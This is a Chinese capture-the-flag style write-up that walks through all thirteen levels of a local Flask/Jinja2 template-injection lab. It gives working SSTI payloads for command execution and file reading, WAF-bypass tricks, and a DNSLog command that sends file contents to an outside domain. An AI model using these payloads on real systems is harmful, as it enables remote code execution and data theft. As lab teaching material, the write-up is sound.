---
title: sstilabs 靶场
categories:
  - 2026极客
  - Web
tags:
  - SSTI
  - Jinja2
  - Flask
  - 靶场
description: web 中等
abbrlink: 1bfb3d39
disableNunjucks: true
date: 2026-12-31 23:00:00
---

<!-- more -->

- SSTI 模板注入本质是链条构造：从已知对象或 Jinja 全局变量出发，沿属性、字典键、函数的 `__globals__` 一步步走到命令执行或文件读取
- WAF 拦哪个字符就换一种等价写法，核心是让链条不断
- 靶场为 sstilabs（Flask + Jinja2），本地地址 `http://127.0.0.1:5000/level/1` 到 `/level/13`
- 环境：Python 3.13.14、Flask 3.1.3、Jinja2 3.1.6；入口是 POST 表单的 `code` 字段，返回体是 `Hello <渲染结果>`
- flag 为 `SSTILAB{enjoy_flask_ssti}`

## 1. 关卡过滤一览

| 关卡 | WAF 或行为 | 绕过要点 |
| --- | --- | --- |
| 1 | 无过滤 | 枚举子类，构造到 `os._wrap_close` |
| 2 | 过滤 `{{` | 改用 `{% print(...) %}` |
| 3 | 无过滤，只返回 `correct` / `wrong` | 布尔盲注或带外通道 |
| 4 | 过滤 `[` `]` | `__getitem__()` 代替下标，`attr` 过滤器代替点号 |
| 5 | 过滤 `'` `"` | `dict(flag=1)` 加 `join` 构造无引号字符串 |
| 6 | 过滤 `_` | 字符串内用 `\u005f` 转义，点号后用 `attr` 过滤器 |
| 7 | 过滤 `.` | `attr` 过滤器，或用方括号 |
| 8 | 过滤 `class` `arg` `form` `value` `data` `request` `init` `global` `open` `mro` `base` `attr` | `~` 拆词拼接，或过滤器拼字符串 |
| 9 | 过滤 `0-9` | 用 `lipsum`，或用 `length`、`true` 构造数字 |
| 10 | 前置 `{% set config=None %}{% set self=None %}` | `url_for.__globals__['current_app'].config` |
| 11 | 过滤 `'` `"` `+` `request` `.` `[` `]` | `dict(__globals__=1)` 加 `join`，再用 `attr` 过滤器 |
| 12 | 过滤 `_` `.` `0-9` `\` `'` `"` `[` `]` | 从 `lipsum` 的字符串里取下划线和空格，用 `length` 造数字 |
| 13 | 过滤 `_` `.` `\` `'` `"` `request` `+` `class` `init` `arg` `config` `app` `self` `[` `]` | 复用第 12 关的构造，payload 里不出现被禁词 |

## 2. 常见模块与绕过积木

### 命令执行入口

| 入口 | 说明 |
| --- | --- |
| `os._wrap_close` | 子类枚举常见命中；`__init__.__globals__` 里有 `popen`、`__builtins__`，可直接 `__globals__.popen("cmd").read()` |
| `subprocess.Popen` | 可实例化执行，也可从 `__init__.__globals__` 里取 `os` |
| `os.system` | 只执行命令，不回显 |
| `os.popen` | 返回文件对象，`.read()` 拿命令输出 |
| `linecache` | 常见中转模块，旧版本里能通过它的 globals 拿到 `os` |

- `subprocess.Popen` 直接执行：`Popen("cmd", shell=True, stdout=-1).communicate()[0].strip()`
- 本机 Python 3.13.14 下 `os._wrap_close` 的下标是 160，`"".__class__.__base__.__subclasses__()[160].__init__.__globals__.popen("type flag").read()` 就能直接读到文件
- 类名和下标随 Python 版本、已导入模块变化，实际做题先枚举再取值

### 文件读取与模块导入

- `lipsum` 是 Jinja 注入的默认全局函数，它的 `__globals__` 里带 `os` 和 `__builtins__`，是最短跳板：

```jinja
{{lipsum.__globals__.__builtins__.open("flag").read()}}
```

- `_frozen_importlib_external.FileLoader` 的 `get_data` 可以直接读文件：

```jinja
{{"".__class__.__base__.__subclasses__()[138].get_data(0,"flag")}}
```

- **原理**
  - `get_data` 的定义是 `get_data(self, path)`，从类上调用属于未绑定方法，第一个参数 `0` 是占位 `self`，真正的文件路径是第二个参数
  - 返回值是 `bytes`，回显形如 `b'SSTILAB{enjoy_flask_ssti}'`，下标 138 是当前环境里 `FileLoader` 的位置
- 具有导入功能的类 `_frozen_importlib.BuiltinImporter`，可以调用 `load_module` 直接加载 `os`：

```jinja
{{"".__class__.__base__.__subclasses__()[122].load_module("os").popen("type flag").read()}}
```

- 已经拿到 `os._wrap_close.__init__.__globals__` 时，里面直接有 `popen`，也可以不再走 `__builtins__.__import__`

### 恢复 `__builtins__`

- 链上的 `__globals__` 里找不到 `__builtins__` 时，从下面这些类的 `__init__.__globals__` 里取：
  - `warnings.catch_warnings`
  - `site._Printer`
  - `codecs.IncrementalDecoder`
- 写法：`类.__init__.__globals__["__builtins__"]["open"]("flag").read()`，或取 `["__import__"]("os")`
- Python 3.13 的 `site` 已经没有 `_Printer`，这些类是否存在、下标多少都以现场枚举为准

### 基类、索引与字典取值

- `__mro__` 是当前类及父类的元组，和 `__base__` 作用差不多；`__base__` 取第一个父类，`__mro__[-1]` 一般是 `object`
- `[` `]` 被过滤：`__getitem__(i)` 等价 `[i]`
- 字典取值有两种等价写法：`__getitem__("键名")`，或 `|attr("get")("键名")`
- `.` 被过滤：`|attr("__class__")` 等价 `.__class__`
- 点号和方括号同时被禁时，`|attr("get")(键名)` 是字典取值的通路
- 子类下标不固定：先 `{{"".__class__.__base__.__subclasses__()}}` 打印全部子类，复制到 Word 里换行编号再搜索类名；Word 第 N 行对应下标 N-1

### 字符串、数字与空格

- 无引号字符串：`dict(flag=1)|join` 生成 `flag`；`|join` 取字典的所有键并拼接
- 字符串拼接：
  - `~` 波浪号：Jinja 的字符串拼接，两边先转成字符串，如 `"__cla"~"ss__"`
  - `+` 加号：字符串相加，如 `'__cla'+'ss__'`
  - 变量拼接：`{% set a="__cla" %}{% set b="ss__" %}{{ a~b }}`
- 过滤器拼字符串：
  - `reverse` 反转：`"__ssalc__"|reverse` 得到 `__class__`
  - `replace` 替换：`"__claee__"|replace("ee","ss")` 得到 `__class__`
  - `join` 拼接：`["__cla","ss__"]|join` 得到 `__class__`
- 从 `lipsum|string|list` 取字符：下标 18 是 `_`，下标 9 是空格；`|attr("pop")(18)` 或 `|attr("__getitem__")(18)` 等价于 `[18]`
- 生成器取空格：`{}|select()` 生成一个生成器对象，转字符串后形如 `<generator object select_or_reject at 0x7f8b9c3b2a90>`，下标 10 正好是空格
  - 写法：`{{({}|select()|string|list)|attr("pop")(10)}}`
  - `attr` 这里是在调 `pop` / `__getitem__` 按下标取字符
- 数字构造：
  - `dict(aaaaaaaaa=a)|join|count` 得到 `9`，`|length` 同理
  - `true` / `false` 就是 `1` / `0`，可作列表下标，也能进行加减乘除（`{{ true+true }}` 得 2）
- Unicode 与十六进制转义：
  - `\u005f` 和 `\x5f` 都表示 `_`，WAF 检查原始文本时看不到下划线，Jinja 解析字符串时还原
  - 转义只能写在字符串内部，直接写在点号后面会语法错误：点号后面是标识符（Identifier，变量名或属性名），标识符只能由字母、数字、下划线组成，不允许反斜杠，所以要用 `|attr("转义后的字符串")`
- `/` 被过滤：
  - 用 `chr(47)` 拼出 `/`：`open(chr(47)+"etc"+chr(47)+"passwd")`
  - 或用环境变量 `PATH` 的第一个字符，通常是 `/`（`${PATH:0:1}`）
  - `requests` 模块涉及 HTTP 协议的 URL 请求会一起失效，反弹 shell 也会失败
- `\` 被过滤时（第 12、13 关），`\u005f`、`\x5f` 这类编码绕过失效，改用 `lipsum|string|list` 取字符

## 3. 逐关记录

### Level 1：无过滤

- 输入 `{{"".__class__.__base__.__subclasses__()}}` 打印所有子类：

![Level 1 枚举子类](01-level1-enum.png)

- 把返回的所有类复制到 Word，换行编号，搜索能读取文件或执行命令的内置类，比如 `os._wrap_close`

![Word 里搜索 os._wrap_close](02-word-subclasses.png)

- Word 里 `os._wrap_close` 在第 161 行，下标从 0 开始，减一后取 `[160]`
- 在 `[160]` 后面用 `[]` 选中并调用 `.__init__`，再取 `.__globals__`：函数对象的 globals 是它所在文件里的全部全局变量；同一个文件下两个函数的 globals 返回的是同一个字典
- 在 globals 里找 `__builtins__`：解释器启动时自动加载的内建函数集合，里面有命令执行和模块导入函数：

![Word 里搜索 __builtins__](03-word-builtins.png)

- 找到 `__import__` 后就不需要 `eval`，直接导入 `os` 调 `popen` 列目录：

```jinja
{{"".__class__.__base__.__subclasses__()[160].__init__.__globals__.__builtins__.__import__("os").popen("ls").read()}}
```

![Level 1 ls 当前目录](04-level1-ls.png)

- 看到 `flag` 目录，读文件拿 flag：

```jinja
{{"".__class__.__base__.__subclasses__()[160].__init__.__globals__.__builtins__.__import__("os").popen("cat flag").read()}}
```

![Level 1 读 flag](05-level1-flag.png)

- 靶场在 Windows 上，`ls`、`cat` 能用是因为 PATH 里有 Git 的 Unix 工具；cmd 原生对应的是 `dir` 和 `type flag`

`SSTILAB{enjoy_flask_ssti}`

### Level 2：过滤 `{{`

- WAF 只判断 `"{{" in s`，把 `{{` 换成 `{%` 也能执行
- `{{ }}` 是表达式标签，内容会被渲染输出；`{% %}` 是语句标签，用于逻辑控制和赋值，本身默认不输出任何内容，需要用 `print` 明确输出
- 先验证 `{%print(7*7)%}` 返回 `Hello 49`：

![Level 2 print 语句](06-level2-print.png)

- 把第 1 关的表达式整个放进 `print()`：

```jinja
{%print("".__class__.__base__.__subclasses__()[160].__init__.__globals__.__builtins__.__import__("os").popen("cat flag").read())%}
```

![Level 2 拿到 flag](07-level2-flag.png)

`SSTILAB{enjoy_flask_ssti}`

### Level 3：只有布尔值

- 第 3 关不返回渲染内容：`render_template_string(code)` 不抛异常返回 `correct`，抛异常返回 `wrong`
- 没有数据回显，只有布尔值，有三种思路：
  - 反弹 shell：模板里用 `os.system` 起反弹 shell，回显在监听的终端；本关靶场在 Windows，bash 反弹 shell 不适用，属于 Linux 目标的做法
  - DNSLog 带外注入：把命令输出拼进域名发请求，例如 `ping -c 1 \`cat flag\`.dnslog.cn`，去 DNS 平台看解析记录；要求目标能出网
  - 纯盲注：把 `correct` / `wrong` 当 oracle，构造条件表达式逐位比较
- 条件为真时执行 `1/0` 触发异常返回 `wrong`，条件为假返回 `correct`：

```jinja
{% if "".__class__.__base__.__subclasses__()[160].__init__.__globals__.__builtins__.__import__("os").popen("type flag").read().strip() == "SSTILAB{enjoy_flask_ssti}" %}{{1/0}}{% endif %}
```

- 返回 `wrong` 说明条件成立，返回 `correct` 说明不成立；把比较部分换成 `startswith(...)` 或逐字符比较即可盲注出完整内容

### Level 4：过滤方括号

- WAF 拦截 `[` 和 `]`
- 一开始把 `__getitem__` 和 `attr` 过滤器组合想复杂了，其实下标只用 `__getitem__()` 就够：
  - `|attr("__class__")` 等价于 `.__class__`
  - `__getitem__()` 等价于 `[]`
- 另一种超短 payload：Jinja 默认全局函数 `lipsum` 自带 `os` 模块，直接执行 `type flag`：

```jinja
{{lipsum.__globals__.os.popen("type flag").read()}}
```

![Level 4 lipsum 短 payload](08-level4-lipsum.png)

- 常规链写法：

```jinja
{{"".__class__.__base__.__subclasses__().__getitem__(160).__init__.__globals__.__getitem__("popen")("type flag").read()}}
```

`SSTILAB{enjoy_flask_ssti}`

### Level 5：过滤引号

- WAF 拦截 `'` 和 `"`
- 先想把带引号的字符串通过 URL 传进去，用 `request.args.Q` 读取 URL 里名为 `Q` 的 GET 参数；失败，表单是 POST 提交到 `/level/5`，前端提交时 URL 上的查询参数被丢掉，`request.args` 取不到值，打开不存在的文件直接报错
- 绕法：`dict(flag=1)` 生成字典，`|join` 提取所有键并拼接成字符串 `flag`，全程不用引号：

```jinja
{{lipsum.__globals__.__builtins__.open(dict(flag=1)|join).read()}}
```

![Level 5 dict 加 join 构造字符串](09-level5-dict.png)

`SSTILAB{enjoy_flask_ssti}`

### Level 6：过滤下划线

- WAF 拦截 `_`
- 在字符串内部用 Unicode 转义 `\u005f` 表示 `_`：WAF 检查原文时没有下划线，Jinja 解析字符串时还原成下划线
- 转义只能放在字符串里，直接写在点号后面会触发语法错误：点号后面跟的是标识符，标识符不允许出现反斜杠
- 所以用 `|attr("转义后的字符串")` 把属性名当字符串传进去：

```jinja
{{(lipsum|attr("\u005f\u005fglobals\u005f\u005f")|attr("\u005f\u005fgetitem\u005f\u005f")("\u005f\u005fbuiltins\u005f\u005f")|attr("get")("open")("flag")|attr("read")())}}
```

![Level 6 Unicode 转义加 attr](10-level6-unicode.png)

- `\x5f` 也是下划线，可以替换 `\u005f`

`SSTILAB{enjoy_flask_ssti}`

### Level 7：过滤点号

- WAF 拦截 `.`
- 前面已经在用 `|attr("属性名")` 绕点号，直接把链上的点全部换掉：

```jinja
{{(lipsum|attr("__globals__")|attr("get")("__builtins__")|attr("get")("open")("flag")|attr("read")())}}
```

![Level 7 attr 绕点号](11-level7-attr.png)

- `|attr("get")(键名)` 和 `__getitem__(键名)` 都能做字典取值

`SSTILAB{enjoy_flask_ssti}`

### Level 8：过滤关键词

- WAF 黑名单：`class`、`arg`、`form`、`value`、`data`、`request`、`init`、`global`、`open`、`mro`、`base`、`attr`
- 用 `~` 把关键词拆成两段字符串再拼接：WAF 看不到完整单词，Jinja 先拼接再当属性名或键名用
- `subclasses` 里也含 `class`，同样要拆：

```jinja
{{""["__cl"~"ass__"]["__ba"~"se__"]["__subcl"~"asses__"]()[160]["__in"~"it__"]["__gl"~"obals__"]["__buil"~"tins__"]["op"~"en"]("flag").read()}}
```

![Level 8 波浪号拼接](12-level8-concat.png)

- 其它拼接方式：
  - `+` 拼接：`'__cla'+'ss__'`
  - 变量拼接：`{%set a="__cla"%}{%set b="ss__"%}{{a~b}}`
  - 过滤器拼接：

```jinja
{%set a="__ssalc__"|reverse%}{{()[a]}}
{%set a="__claee__"|replace("ee","ss")%}{{()[a]}}
{%set a=["__cla","ss__"]|join%}{{()[a]}}
```

  - `chr()` 按 ASCII 码生成字符，也能拼出被过滤的字符

`SSTILAB{enjoy_flask_ssti}`

### Level 9：过滤数字

- WAF 拦截 `0`–`9`
- 最简单的是直接用 `lipsum`，链上不需要数字：

```jinja
{{lipsum.__globals__['os'].popen('type flag').read()}}
```

![Level 9 lipsum 无数字](13-level9-lipsum.png)

- 一定要用下标时，数字可以这样构造：
  - `true` / `false` 当 `1` / `0` 用作列表下标，还能做加减乘除
  - `|length` / `|count` 计算字符串长度得到数字
  - 嵌套运算可以组合出任意数字：

```jinja
{% set a='aaaaaaaaaa'|length*'aaaaaaaaaa'|length*'aa'|length-'a'|length %}{{''.__class__.__base__.__subclasses__()[a].__init__.__globals__['os'].popen('ls /').read()}}
```

- 上面 `a` 算出来是 `199`，只是演示数字构造，实际下标换成枚举结果

`SSTILAB{enjoy_flask_ssti}`

### Level 10：config 被置空

- WAF 在输入前拼上 `{% set config=None%}{% set self=None%}`，`config` 和 `self` 都被赋成 `None`，直接看 `config` 拿不到配置
- 这关目的不是拿 flag，是查看 `config`
- `current_app` 在当前上下文中动态指向正在处理请求的那个 Flask 应用实例，是它的代理；找到 `current_app` 就等于找到当前的 `config`
- `url_for` 的 `__globals__` 里有 `current_app`：

```jinja
{{url_for.__globals__['current_app'].config}}
```

![Level 10 current_app 看 config](14-level10-current-app.png)

- 也可以走 `get_flashed_messages`：`{{get_flashed_messages.__globals__['current_app'].config}}`

### Level 11：引号、点号、加号、request、方括号

- WAF 黑名单：`'` `"` `+` `request` `.` `[` `]`
- 下划线没有被过滤，可以用 `dict(__globals__=1)|join` 直接构造带下划线的属性名字符串
- 引号用 `dict(k=v)|join` 省掉，点号和方括号用 `|attr` 替代：

```jinja
{% set g=dict(__globals__=1)|join %}
{% set getitem=dict(__getitem__=1)|join %}
{% set b=dict(__builtins__=1)|join %}
{% set op=dict(open=1)|join %}
{% set flag=dict(flag=1)|join %}
{% set read=dict(read=1)|join %}
{{(lipsum|attr(g)|attr(getitem)(b)|attr(getitem)(op)(flag)|attr(read)())}}
```

![Level 11 dict 加 join 绕引号](15-level11-dict.png)

- 也可以换成 `os` + `popen` 的链，命令用 `cat` 和 `flag` 拼成 `cat flag`

`SSTILAB{enjoy_flask_ssti}`

### Level 12：下划线、数字、点号、引号、方括号、反斜杠

- WAF 黑名单：`_` `.` `0-9` `\` `'` `"` `[` `]`
- 在第 11 关思路上解决下划线和数字：
  - `lipsum|string|list` 下标 18 是 `_`，下标 9 是空格
  - `pop` 字符串用 `dict(pop=a)|join` 构造，通过 `|attr(pop)(18)` 取第 18 个字符
  - 数字用 `dict(aaaaaaaaa=a)|join|count` 得到 `9`，再用 `nine+nine` 得到 `18`
- 用这些片段拼出 `__globals__`、`__getitem__`、`cat flag`：

```jinja
{% set nine=dict(aaaaaaaaa=a)|join|count %}
{% set eighteen=nine+nine %}
{% set pop=dict(pop=a)|join %}
{% set xiahuaxian=(lipsum|string|list)|attr(pop)(eighteen) %}
{% set globals=(xiahuaxian,xiahuaxian,dict(globals=a)|join,xiahuaxian,xiahuaxian)|join %}
{% set getitem=(xiahuaxian,xiahuaxian,dict(getitem=a)|join,xiahuaxian,xiahuaxian)|join %}
{% set space=(lipsum|string|list)|attr(pop)(nine) %}
{% set os=dict(os=a)|join %}
{% set popen=dict(popen=a)|join %}
{% set cat=dict(cat=a)|join %}
{% set cmd=(cat,space,dict(flag=a)|join)|join %}
{% set read=dict(read=a)|join %}
{{(lipsum|attr(globals))|attr(getitem)(os)|attr(popen)(cmd)|attr(read)()}}
```

![Level 12 用 length 造数字](16-level12-length.png)

`SSTILAB{enjoy_flask_ssti}`

### Level 13：综合过滤

- WAF 黑名单：`_` `.` `\` `'` `"` `request` `+` `class` `init` `arg` `config` `app` `self` `[` `]`
- 看起来几乎全禁，其实就是前面知识的组合：第 12 关的 payload 里没有 `+`、`request`、`class`、`init`、`arg`、`config`、`app`、`self`，直接复用即可
- 第 13 关不拦数字，下标直接写 `18` 和 `9`：

```jinja
{% set pop=dict(pop=a)|join %}
{% set xiahuaxian=(lipsum|string|list)|attr(pop)(18) %}
{% set globals=(xiahuaxian,xiahuaxian,dict(globals=a)|join,xiahuaxian,xiahuaxian)|join %}
{% set getitem=(xiahuaxian,xiahuaxian,dict(getitem=a)|join,xiahuaxian,xiahuaxian)|join %}
{% set space=(lipsum|string|list)|attr(pop)(9) %}
{% set os=dict(os=a)|join %}
{% set popen=dict(popen=a)|join %}
{% set cat=dict(cat=a)|join %}
{% set cmd=(cat,space,dict(flag=a)|join)|join %}
{% set read=dict(read=a)|join %}
{{(lipsum|attr(globals))|attr(getitem)(os)|attr(popen)(cmd)|attr(read)()}}
```

![Level 13 综合 payload](17-level13-payload.png)

`SSTILAB{enjoy_flask_ssti}`
